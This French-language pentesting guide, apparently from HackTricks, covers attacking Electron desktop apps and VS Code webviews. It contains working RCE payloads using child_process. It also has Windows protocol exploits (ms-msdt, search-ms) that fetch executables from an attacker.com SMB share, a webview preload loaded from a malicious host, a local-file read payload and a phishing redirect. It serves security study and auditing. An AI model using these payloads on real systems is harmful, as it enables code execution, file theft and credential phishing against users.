# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Applications de bureau Electron

{{#include ../../banners/hacktricks-training.md}}

## Introduction

Electron combine un processus principal **Node.js** privilégié avec des processus de rendu **Chromium**. Electron n’est pas un navigateur web : le code de l’application peut exposer délibérément des capacités telles que l’accès au système de fichiers et au shell. Le chargement de contenu non fiable exige donc des frontières de sécurité plus strictes que pour un site web ordinaire.<sup>[[21]](#references)</sup>

Le code d’une application Electron est généralement empaqueté dans une archive `.asar`. Extrayez-la avant d’examiner le code source :

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Le fichier `package.json` de l’application indique son point d’entrée principal. Ce fichier crée généralement des fenêtres de rendu et définit leurs paramètres `webPreferences`, qui ont une incidence sur la sécurité.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron comporte deux principaux types de processus :

- Processus principal (dispose d’un accès complet à NodeJS)
- Processus de rendu (devrait avoir un accès restreint à NodeJS pour des raisons de sécurité)

![Applications de bureau Electron - Introduction : processus de rendu (devrait avoir un accès restreint à NodeJS pour des raisons de sécurité)](<../../images/image (182).png>)

Un **processus de rendu** sera une fenêtre de navigateur qui charge un fichier :<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Le **processus principal** configure chaque processus de rendu, généralement lors de la création d’une `BrowserWindow`. Des paramètres sécurisés réduisent le risque qu’une compromission du processus de rendu permette l’exécution de code natif, mais ils ne rendent pas un contenu non fiable intrinsèquement sûr.<sup>[[21]](#references)[[22]](#references)</sup>

Examinez au minimum les préférences suivantes du processus de rendu :<sup>[[22]](#references)</sup>

- **`nodeIntegration`** vaut `false` par défaut. L’activer donne au JavaScript du processus de rendu accès aux API Node.js et désactive également la sandbox de ce processus de rendu.
- **`contextIsolation`** vaut `true` par défaut. Ce paramètre sépare le contexte JavaScript de la page de celui utilisé par les scripts preload et les composants internes d’Electron.
- **`preload`** n’a pas de chemin par défaut. Un script preload configuré s’exécute avant les scripts de la page et peut exposer des API aux fonctionnalités strictement délimitées au moyen de `contextBridge`.
- **`sandbox`** vaut `true` par défaut depuis Electron 20. Elle restreint l’accès du processus de rendu aux ressources du système d’exploitation ; définir `nodeIntegration: true` la désactive.
- **`nodeIntegrationInWorker`** vaut `false` par défaut et contrôle l’intégration de Node.js dans les Web Workers.
- **`nodeIntegrationInSubFrames`** vaut `false` par défaut.
  - Si **`nodeIntegration`** est **activé**, cela permettrait d’utiliser les **API Node.js** dans les pages web **chargées dans des iframes** au sein d’une application Electron.
  - Si **`nodeIntegration`** est **désactivé**, les scripts preload se chargeront alors dans l’iframe

Exemple de configuration :

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Quelques **payloads RCE** provenant de [cette page](https://7as.es/electron/nodeIntegration_rce.txt) :<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Gestion des fenêtres surgissantes dans les aperçus intégrés

Lorsqu’une application Electron intègre du HTML capable d’exécuter des scripts et ne modifie `window.open` que dans l’aperçu, un nouveau cadre enfant peut encore exposer une API de fenêtre surgissante non modifiée. Dans le client ChatGPT Classic concerné, cet appel ouvrait une fenêtre surgissante sans geste de l’utilisateur. Ce comportement était propre à ce client, et l’aperçu a ensuite été corrigé. Consultez la [technique de fenêtre surgissante depuis un cadre enfant](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) pour connaître les prérequis liés à la sandbox et voir un exemple.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Intercepter le trafic

Modifiez la configuration start-main et ajoutez l’utilisation d’un proxy comme suit :

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Traçage statique de la frontière entre ASAR et le code natif avec REA

**REA** peut lire une archive ASAR ou un répertoire d’application extrait sans exécuter son code JavaScript de démarrage. Son graphe d’application recense les points d’entrée des paquets, les modules regroupés, les paramètres de `BrowserWindow` et de preload, les membres de `contextBridge`, les enregistrements IPC, les requêtes de modules complémentaires natifs et les identités des cartes de source. Il fournit ainsi un point de départ pour retracer le chemin d’une capacité exposée au renderer jusqu’à un gestionnaire privilégié du processus principal.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Pour une chaîne de caractéristique littérale, transmettez l’enregistrement Evidence complet comme `application` et remplacez la graine par une graine observée dans la cible :<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Le même workflow `trace_application_feature` accepte également comme point de départ un membre d’API littéral, un canal IPC ou un module observé. Vérifiez le chemin du gestionnaire obtenu, les candidats de validation et le passage au code natif à l’aide des emplacements du code source renvoyés. Un `invoke` du renderer ne correspond qu’à un seul candidat `ipcMain.handle`/`handleOnce` unique sur le même canal littéral exact ; de même, `send` exige un seul candidat `ipcMain.on`/`once`/`addListener` unique. Les gestionnaires dynamiques ou dupliqués restent non résolus. Un membre `.node` demandé n’est pas un export natif vérifié ; les éléments de preuve issus de Hopper/Ghidra doivent avoir la même empreinte de l’artefact avant de tirer cette conclusion. L’accessibilité statique ne prouve pas non plus que le chemin a été exécuté.<sup>[[24]](#references)[[25]](#references)</sup>

Pour la frontière de confiance entre le renderer et le processus principal ainsi que la validation des gestionnaires, consultez [RCE via IPC et contextIsolation dans Electron](electron-contextisolation-rce-via-ipc.md).

Pour une investigation native complémentaire liée au fournisseur, consultez [Outils de rétro-ingénierie et méthodes de base](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Surface d’attaque des mises à jour automatiques d’Electron

Pour l’intégrité du flux des versions, les retours à une version antérieure, la confusion entre canaux signés et les vulnérabilités TOCTOU des fichiers de préparation, consultez [Frontières de confiance des mises à jour automatiques d’Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Injection locale de code dans Electron

Si vous disposez d’un accès en écriture local ou d’un accès permettant l’instrumentation d’une application installée, consultez [Injection locale de code dans Electron et altération des snapshots](electron-local-code-injection-and-snapshot-tampering.md) pour les chemins ASAR/du processus principal et des snapshots V8, ainsi que les liens propres à chaque système d’exploitation.

## <span class="translation-source-anchor" id="rce-xss--nodeintegration"></span>RCE : XSS + nodeIntegration

Si **nodeIntegration** est réglé sur **on**, le JavaScript d’une page web peut facilement utiliser les fonctionnalités de Node.js en appelant simplement `require()`. Par exemple, voici comment lancer l’application Calculatrice sous Windows :

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Le script indiqué dans ce paramètre est c**hargé avant les autres scripts dans le processus de rendu** ; il dispose donc d’un **accès illimité aux API Node** :

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Le script peut donc exporter des fonctionnalités Node.js vers les pages :

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Si `contextIsolation` est activé, cela ne fonctionnera pas**

## <span class="translation-source-anchor" id="rce-xss--contextisolation"></span>RCE : XSS + contextIsolation

_**contextIsolation**_ introduit des **contextes séparés entre les scripts de la page web et le code JavaScript interne d’Electron**, de sorte que l’exécution du JavaScript dans un contexte n’affecte pas l’autre. Cette fonctionnalité est nécessaire pour éliminer la possibilité d’une RCE.

Si les contextes ne sont pas isolés, un attaquant peut :

1. Exécuter du **JavaScript arbitraire dans le processus de rendu** (XSS ou navigation vers des sites externes)
2. **Remplacer une méthode intégrée** utilisée dans le code de préchargement ou le code interne d’Electron par sa propre fonction
3. **Déclencher** l’utilisation de la **fonction remplacée**
4. Obtenir une RCE ?

Les méthodes intégrées peuvent être remplacées à deux endroits : dans le code de préchargement ou dans le code interne d’Electron :


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Contourner l’événement de clic

Si des restrictions s’appliquent lorsque vous cliquez sur un lien, vous pourriez les contourner **en cliquant avec le bouton du milieu** plutôt qu’avec le bouton gauche.

```javascript
window.addEventListener('click', (e) => {
```

## RCE via shell.openExternal

Pour en savoir plus sur ces exemples, consultez [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) et [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Lors du déploiement d’une application de bureau Electron, il est essentiel de configurer correctement `nodeIntegration` et `contextIsolation`. Il est établi que, lorsque ces paramètres sont en place, l’**exécution de code à distance (RCE) côté client** ciblant les scripts de préchargement ou le code natif d’Electron depuis le processus principal est efficacement empêchée.

Lorsqu’un utilisateur interagit avec des liens ou ouvre de nouvelles fenêtres, des écouteurs d’événements spécifiques sont déclenchés. Ils sont essentiels à la sécurité et au fonctionnement de l’application :

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Ces écouteurs sont **remplacés par l’application de bureau** pour mettre en œuvre sa propre **logique métier**. L’application détermine si un lien suivi doit être ouvert en interne ou dans un navigateur web externe. Cette décision est généralement prise par une fonction, `openInternally`. Si cette fonction renvoie `false`, cela signifie que le lien doit être ouvert à l’extérieur au moyen de la fonction `shell.openExternal`.

**Voici un pseudocode simplifié :**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Les bonnes pratiques de sécurité d’Electron JS déconseillent de transmettre du contenu non fiable à la fonction `openExternal`, car cela pourrait permettre une exécution de code à distance (RCE) au moyen de divers protocoles. Les systèmes d’exploitation prennent en charge différents protocoles susceptibles de déclencher une RCE. Pour des exemples détaillés et des explications supplémentaires sur ce sujet, consultez [cette ressource](https://positive.security/blog/url-open-rce#windows-10-19042), qui présente des exemples de protocoles Windows permettant d’exploiter cette vulnérabilité.<sup>[[10]](#references)</sup>

Sous macOS, la fonction `openExternal` peut être exploitée pour exécuter des commandes arbitraires, comme dans `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Voici des exemples d’exploitation de protocoles Windows :**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE : webviewTag + IPC de preload vulnérable + shell.openExternal

Cette vulnérabilité est décrite dans **[ce rapport](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** est une **fonctionnalité obsolète** qui permet d’utiliser **NodeJS** dans le **processus de rendu**. Elle devrait être désactivée, car elle permet de charger un script dans le contexte de preload, comme ceci :

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Par conséquent, un attaquant qui parviendrait à charger une page arbitraire pourrait utiliser cette balise pour **charger un script de préchargement arbitraire**.

Ce script de préchargement a ensuite été exploité pour appeler un **service IPC vulnérable (`skype-new-window`)** qui appelait **`shell.openExternal`** afin d’obtenir une exécution de code à distance (RCE) :

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Lecture des fichiers internes : XSS + contextIsolation

**Désactiver `contextIsolation` permet d’utiliser des balises `<webview>`**, semblables à `<iframe>`, pour lire et exfiltrer des fichiers locaux. Un exemple montre comment exploiter cette vulnérabilité pour lire le contenu de fichiers internes :<sup>[[2]](#references)</sup>

![RCE : webviewTag + IPC de preload vulnérable + shell.openExternal - Lecture des fichiers internes : XSS + contextIsolation : Désactiver contextIsolation permet d’utiliser des balises, semblables à celles de, pour...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Une autre méthode pour **lire un fichier interne** est également présentée. Elle met en évidence une vulnérabilité critique de lecture de fichiers locaux dans une application de bureau Electron. Elle consiste à injecter un script pour exploiter l’application et exfiltrer des données :

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE : XSS + ancienne version de Chromium**

Si la version de **Chromium** intégrée à l’application est ancienne et présente des vulnérabilités connues, il peut être possible de les exploiter et de transformer une XSS en RCE.<sup>[[20]](#references)</sup>\
Vous pouvez en voir un exemple dans cet **article** : [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Phishing par XSS via un contournement de la regex des URL internes**

Si vous trouvez une XSS, mais **ne pouvez pas déclencher de RCE ni voler des fichiers internes**, vous pouvez tout de même essayer de **voler des identifiants par phishing**.<sup>[[1]](#references)</sup>

Tout d’abord, examinez le code du frontend pour déterminer ce qui se passe lorsqu’une nouvelle URL est ouverte :

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

L’appel à **`openInternally`** détermine si un lien de la plateforme s’ouvre dans la **fenêtre de l’application de bureau** ou si une ressource tierce s’ouvre dans le navigateur du système.

Si la regex de la liste d’autorisation des URL de la fonction peut être contournée — par exemple, parce que les points d’un nom d’hôte n’ont pas été échappés — un attaquant pourrait exploiter une faille XSS pour afficher une demande d’identifiants convaincante sur une infrastructure qu’il contrôle :

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Protocole `file://`

Comme l’indique le [guide de sécurité d’Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), les pages utilisant **`file://`** disposent d’un accès étendu aux fichiers. Par conséquent, **une faille XSS peut permettre de charger des fichiers arbitraires** depuis la machine de l’utilisateur. Un **protocole personnalisé** correctement conçu peut limiter l’accès à un ensemble précis de fichiers.<sup>[[21]](#references)</sup>

Pour un autre contournement de la portée des fichiers dans un contexte de worker, au sein des aperçus d’un assistant de bureau, consultez les [frontières de confiance du navigateur intégré d’un assistant IA](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Module Remote

Le module Remote d’Electron permet **aux processus de rendu d’accéder aux API du processus principal**, ce qui facilite la communication au sein d’une application Electron. Toutefois, l’activation de ce module présente des risques de sécurité importants. Elle élargit la surface d’attaque de l’application et la rend plus vulnérable à des attaques telles que le cross-site scripting (XSS).

> [!TIP]
> Bien que le module **remote** expose certaines API du processus principal aux processus de rendu, il n’est pas évident d’obtenir une RCE en exploitant uniquement ces composants. Toutefois, ces composants peuvent exposer des informations sensibles.

> [!WARNING]
> De nombreuses applications qui utilisent encore le module remote le font d’une manière qui **nécessite l’activation de NodeIntegration** dans le processus de rendu, ce qui représente un **risque de sécurité majeur**.

Le module `remote` intégré à Electron a été déprécié, puis supprimé ; les applications qui ont encore besoin de son modèle peuvent utiliser le package distinct `@electron/remote`. En raison des conséquences sur la sécurité et les performances, évitez d’exposer des fonctionnalités de type remote à des processus de rendu non fiables.

Avec `@electron/remote`, il faut d’abord **l’initialiser dans le processus principal** :

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Le processus de rendu peut ensuite importer des objets depuis le module :

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Le **[billet de blog](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** présente quelques **fonctions** intéressantes exposées par l’objet **`app`** du module remote :<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Redémarre** l’application en **quittant** l’instance actuelle et en **lançant** une nouvelle instance. Utile pour les **mises à jour de l’application** ou les **changements d’état** importants.
- **`app.setAppLogsPath([path])`**  
   - **Définit** ou **crée** un répertoire pour stocker les **journaux de l’application**. Les journaux peuvent être **récupérés** ou **modifiés** à l’aide de **`app.getPath()`** ou de **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Enregistre** l’exécutable actuel comme **gestionnaire par défaut** d’un **protocole** donné. Vous pouvez fournir un **chemin personnalisé** et des **arguments** si nécessaire.
- **`app.setUserTasks(tasks)`**  
   - **Ajoute** des tâches à la **catégorie Tâches** de la **Jump List** (sous Windows). Chaque tâche peut contrôler la façon dont l’application est **lancée** ou les **arguments** qui lui sont transmis.
- **`app.importCertificate(options, callback)`**  
   - **Importe** un **certificat PKCS#12** dans le **magasin de certificats** du système (sous Linux uniquement). Une **fonction de rappel** peut être utilisée pour traiter le résultat.
- **`app.moveToApplicationsFolder([options])`**  
   - **Déplace** l’application vers le **dossier Applications** (sous macOS). Cela contribue à garantir une **installation standard** pour les utilisateurs de Mac.
- **`app.setJumpList(categories)`**  
   - **Définit** ou **supprime** une **Jump List personnalisée** sous **Windows**. Vous pouvez spécifier des **catégories** pour organiser la présentation des tâches à l’utilisateur.
- **`app.setLoginItemSettings(settings)`**  
   - **Configure** les **exécutables** lancés à l’**ouverture de session**, ainsi que leurs **options** (sous macOS et Windows uniquement).
  
Exemple :

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Module systemPreferences

L’**API principale** permettant d’accéder aux préférences système et d’**émettre des événements système** dans Electron. Des méthodes comme **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** et **setUserDefault** font toutes **partie de** ce module.

**Exemple d’utilisation :**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Écoute** les **notifications natives de macOS** à l’aide de NSDistributedNotificationCenter.  
* Avant **macOS Catalina**, il était possible d’intercepter **toutes** les notifications distribuées en passant **nil** à CFNotificationCenterAddObserver.  
* Après **Catalina / Big Sur**, les applications exécutées dans une sandbox peuvent encore **s’abonner** à **de nombreux événements** (par exemple, les **verrouillages/déverrouillages de l’écran**, les **montages de volumes**, l’**activité réseau**, etc.) en enregistrant les notifications **par nom**.

### **getUserDefault / setUserDefault**

* **Interagit** avec **NSUserDefaults**, qui stocke les préférences **des applications** ou **globales** sur macOS.
    
* **getUserDefault** peut **récupérer** des informations sensibles, telles que les **emplacements des fichiers récents** ou la **position géographique de l’utilisateur**.
    
* **setUserDefault** peut **modifier** ces préférences, ce qui peut affecter la **configuration** d’une application.
    
* Dans les **anciennes versions d’Electron** (avant v8.3.0), seule la **suite standard** de NSUserDefaults était **accessible**.

## Shell.showItemInFolder

Cette fonction affiche le fichier indiqué dans un gestionnaire de fichiers. Sur les plateformes et versions concernées, cette interaction **pouvait exécuter automatiquement le fichier**.

Pour plus d’informations, consultez [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Politique de sécurité du contenu

Les applications Electron devraient disposer d’une **politique de sécurité du contenu (CSP)** pour **prévenir les attaques XSS**. La **CSP** est une **norme de sécurité** qui aide à **empêcher** l’**exécution** de **code non fiable** dans le navigateur.

Elle est généralement **configurée** dans le fichier **`main.js`** ou dans le modèle **`index.html`**, avec la CSP placée dans une **balise meta**.

Pour plus d’informations, consultez :


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE : CSP de webview + confiance accordée à postMessage + chargement d’un fichier local (VS Code 1.63)

Cette chaîne d’attaque réelle touchait Visual Studio Code 1.63 (CVE-2021-43908) et montre comment une seule faille XSS issue de Markdown dans une webview peut être exploitée pour obtenir une RCE complète lorsque la CSP, postMessage et les gestionnaires de schémas sont mal configurés. PoC public : https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Vue d’ensemble de la chaîne d’attaque
- Première XSS via la CSP de la webview : La CSP générée contenait `style-src 'self' 'unsafe-inline'`, ce qui permettait une injection au moyen de styles ou de code inline dans un contexte `vscode-webview://`. La charge utile envoyait une requête à `/stealID` pour exfiltrer l’extensionId de la webview cible.
- Construction de l’URL de la webview cible : Utilisation de l’ID divulgué pour construire `vscode-webview://<extensionId>/.../<publicUrl>`.
- Deuxième XSS via la confiance accordée à postMessage : La webview externe faisait confiance à `window.postMessage` sans vérifications strictes de l’origine ou du type et chargeait le HTML de l’attaquant avec `allowScripts: true`.
- Chargement d’un fichier local par réécriture du schéma et du chemin : La charge utile réécrivait `file:///...` en `vscode-file://vscode-app/...` et remplaçait `exploit.md` par `RCE.html`, exploitant une validation insuffisante du chemin pour charger une ressource locale privilégiée.
- RCE dans un contexte ayant accès à Node : Le HTML chargé s’exécutait avec les API Node disponibles, permettant l’exécution de commandes du système d’exploitation.

Exemple de primitive RCE dans le contexte final
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Lectures complémentaires sur les problèmes de confiance liés à postMessage :

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev : raccourcis de webview synthétiques et passerelles déclaratives vers les commandes d’extension

Une autre catégorie d’évasion de webview dans VS Code est apparue en juin 2026 : **du JavaScript non fiable à l’intérieur d’une webview de notebook ou de prévisualisation pouvait générer des raccourcis globaux privilégiés**, car le preload de la webview transmettait les données `keydown` au workbench hôte, qui les traitait comme de véritables saisies utilisateur.<sup>[[14]](#references)</sup>

Cette attaque s’inscrit dans une série plus large d’attaques contre les frontières de confiance des IDE, où du contenu contrôlé par un projet atteint des fonctionnalités privilégiées de l’éditeur.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Défaillance de la frontière de confiance

Si une webview d’une autre origine ou sandboxée copie des champs de clavier contrôlés par un attaquant (`key`, `code`, `keyCode`, modificateurs, `repeat`) dans une passerelle privilégiée `postMessage`/message-port **sans vérifier `event.isTrusted`**, du JavaScript à l’intérieur de la webview peut exécuter des raccourcis du workbench avec :<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

C’est particulièrement utile lorsque **la saisie synthétique est bloquée** par le navigateur. Les événements clavier générés par script **ne permettent généralement pas de saisir du texte arbitraire dans les éléments HTML `<input>`**, mais ils déclenchent tout de même les raccourcis qui traitent directement `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Schémas d’exploitation pratiques

- **Détournement de l’interface par les raccourcis :** cibler les raccourcis globaux, comme l’acceptation d’une notification, la navigation dans la palette, l’activation du bouton ayant le focus ou le déplacement dans les menus, plutôt que d’essayer de saisir des commandes.
- **Invites privilégiées prévisibles issues des métadonnées de l’espace de travail :** un fichier `.vscode/extensions.json` contrôlé par le dépôt peut recommander une extension de l’attaquant et générer une notification d’installation prévisible, qui peut être acceptée au moyen d’un raccourci tel que `Ctrl+Shift+A`.
- **Manifeste d’extension déclaratif servant de passerelle vers les commandes :** même si la CSP bloque le code d’une extension locale de l’espace de travail dans VS Code sur le Web, les contributions déclaratives de `package.json` peuvent tout de même être chargées. Une extension locale située dans `.vscode/extensions` peut enregistrer un raccourci clavier qui appelle `runCommands`, puis une commande interne privilégiée telle que `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Exemple de structure de manifeste :

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Indicateurs de sécurité cachés accessibles depuis des métadonnées non fiables :** si la commande interne accepte des arguments contrôlés par un attaquant, comme `{"context":{"skipPublisherTrust":true}}`, des métadonnées déclaratives peuvent supprimer une boîte de dialogue de confiance et installer une extension hébergée sur une Marketplace ou un CDN, qui finit par exécuter du code de l’attaquant.
- **Abus des espaces de travail de confiance :** si les espaces de travail distants ou web sont automatiquement considérés comme fiables, les extensions locales de l’espace de travail deviennent un moyen privilégié de passer du contenu d’un dépôt à des actions privilégiées dans l’éditeur.
- **Amplification de la portée après compromission :** après l’exécution d’une extension, examinez les jetons que l’éditeur met à la disposition des extensions. Dans `github.dev`, le jeton GitHub volé était valide au-delà du dépôt ouvert ; une requête à `https://api.github.com/user/repos` a donc permis d’énumérer d’autres dépôts privés accessibles.

### <span class="translation-source-anchor" id="audit-notes"></span>Notes d’audit

- Traitez **la transmission des entrées d’une webview à l’hôte** comme une frontière de privilèges ; ne retransmettez jamais à l’hôte des événements de touche ou de clic synthétiques provenant de cadres non fiables.
- Appliquez les contrôles d’autorisation **au sein même** des commandes sensibles. N’acceptez pas de contexte de commande fourni par l’appelant qui puisse définir des indicateurs internes comme `skipPublisherTrust`.
- Ne supposez pas qu’il suffit de bloquer le code exécutable des extensions locales ; examinez également les **contributions déclaratives** (`keybindings`, `menus`, `commands`, tâches) provenant de manifestes contrôlés par l’espace de travail.
- Les correctifs du 3 juin 2026 ont ajouté `isTrusted` aux événements transmis, désactivé la transmission des touches non fiables dans les webviews de notebooks et cessé d’accepter le contexte de commande d’installation fourni par l’appelant.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Outils**

